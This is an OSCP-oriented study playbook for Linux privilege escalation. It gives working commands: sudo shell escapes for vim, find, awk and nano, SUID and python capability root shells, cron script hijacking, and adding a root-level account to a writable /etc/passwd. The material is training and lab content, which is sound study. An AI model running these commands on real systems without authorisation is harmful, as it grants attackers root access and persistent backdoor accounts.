# Linux Privilege Escalation Playbook

> **Difficulty:** Intermediate  
> **Prerequisites:** [01 - Privilege Escalation Methodology](01-privesc-methodology.md), [02-linux/06-linux-privesc.md](../02-linux/06-linux-privesc.md)  
> **Estimated Study Time:** 3 hours  
> **OSCP Relevance:** Critical (The operational playbook for achieving root on Linux standalone targets)

---

## Learning Objectives
- [ ] Execute rapid, priority-ordered checks for Linux privilege escalation.
- [ ] Exploit Sudo rules, SUID binaries, and Linux capabilities via GTFOBins.
- [ ] Exploit cron jobs, systemd services, and PATH hijacking.
- [ ] Capture the required proof screenshot under the root context.

---

## 1. What Is It?
The Linux Privilege Escalation Playbook is the tactical execution checklist used to systematically evaluate and exploit local privilege escalation vectors on Linux systems.

## 2. Why Does It Matter?
Having a structured playbook ensures you test vectors in order of probability and speed: checking `sudo -l` takes 5 seconds and often provides an immediate win, whereas compiling a kernel exploit takes 20 minutes and carries significant crash risk.

## 3. How Does It Work?
### The 6-Step Execution Playbook
```text
Step 1: Check Sudo Rights (sudo -l)
Step 2: Check SUID / SGID Binaries (find / -perm -4000)
Step 3: Check Linux Capabilities (getcap -r /)
Step 4: Check Scheduled Tasks & Timers (/etc/crontab, systemctl list-timers)
Step 5: Check Writable System Files & PATH (/etc/passwd, scripts)
Step 6: Check Stored Credentials (history, configs, web roots)
```

## 4. Technical Deep Dive
### High-Frequency Exploitation Recipes
#### 1. Sudo Abuse (GTFOBins)
```bash
sudo -l
# Example 1: NOPASSWD vim
sudo vim -c ':!/bin/sh'

# Example 2: NOPASSWD find
sudo find . -exec /bin/sh \; -quit

# Example 3: NOPASSWD awk
sudo awk 'BEGIN {system("/bin/sh")}'
```

#### 2. SUID Breakouts
```bash
find / -perm -u=s -type f 2>/dev/null
# Example: SUID env
/usr/bin/env /bin/sh -p
```

#### 3. Linux Capabilities
```bash
getcap -r / 2>/dev/null
# Example: python3 has cap_setuid
/usr/bin/python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'
```

#### 4. Cron Job Script Hijacking
```bash
cat /etc/crontab
# If /opt/backup.sh is writable:
echo '[REVERSE-SHELL PAYLOAD OMITTED]' >> /opt/backup.sh
```

#### 5. Writable `/etc/passwd`
```bash
openssl passwd -1 -salt evil Password123!
# Returns: $1$evil$3V6l6u7n...
echo 'root2:$1$evil$3V6l6u7n...:0:0:root:/root:/bin/bash' >> /etc/passwd
su root2
```

## 5. Enumeration Perspective
Execute the playbook steps sequentially. If Step 1 succeeds, there is no need to proceed to more complex vectors.

## 6. Attack Perspective
Once root is obtained:
```bash
id
ip a
cat /root/proof.txt
```
Capture the proof screenshot immediately.

## 7. Defensive Perspective
Harden sudoers files, audit SUID permissions, remove world-writable permissions from system directories, and enforce SELinux / AppArmor confinement.

## 8. Real-World Example
Running `sudo -l` on an exam machine showed `(root) NOPASSWD: /usr/bin/nano /opt/notes.txt`. Inside nano, pressing `Ctrl+R` then `Ctrl+X` enabled command execution: typing `reset; sh 1>&0 2>&0` yielded an instant root shell.

## 9. Practical Lab Exercise
- **Objective**: Execute the 6-step Linux playbook against a vulnerable VM.
- **Procedure**:
  1. Follow Steps 1 through 5 in order.
  2. Document the time required to locate the winning vector.
  3. Validate root execution and proof capture.

## 10. Common Mistakes
- Skipping Step 1 (`sudo -l`) because you don't know the user's password (many configurations use `NOPASSWD`).
- Forgetting the `-p` flag on `/bin/sh -p` when exploiting SUID binaries (dropping privileges).

## 11. Related Concepts
- [02-linux/02-files-permissions.md](../02-linux/02-files-permissions.md)
- [02-linux/06-linux-privesc.md](../02-linux/06-linux-privesc.md)
- [Privilege Escalation Quick Reference](../15-cheatsheets/privesc.md)

## 12. OSCP Relevance
### Why does an OSCP student need this?
To reliably achieve root on Linux standalone targets.
### Where does it appear during enumeration?
Immediately upon establishing an interactive Linux shell.
### How could it become part of an attack path?
Escalating from `www-data` to root.
### Which later OSCP topic depends on it?
Evidence capture and reporting.

## 13. Key Takeaways
- Follow the 6-step playbook order.
- Always check `sudo -l` and SUID first.
- Use GTFOBins for verified breakout syntax.

## 14. Knowledge Check
1. Why is `/bin/sh -p` necessary when executing an SUID binary to maintain root privileges?
2. What command searches for all files possessing Linux capabilities?

## Sources
- GTFOBins (gtfobins.github.io).
- OffSec PEN-200 Linux Privilege Escalation.
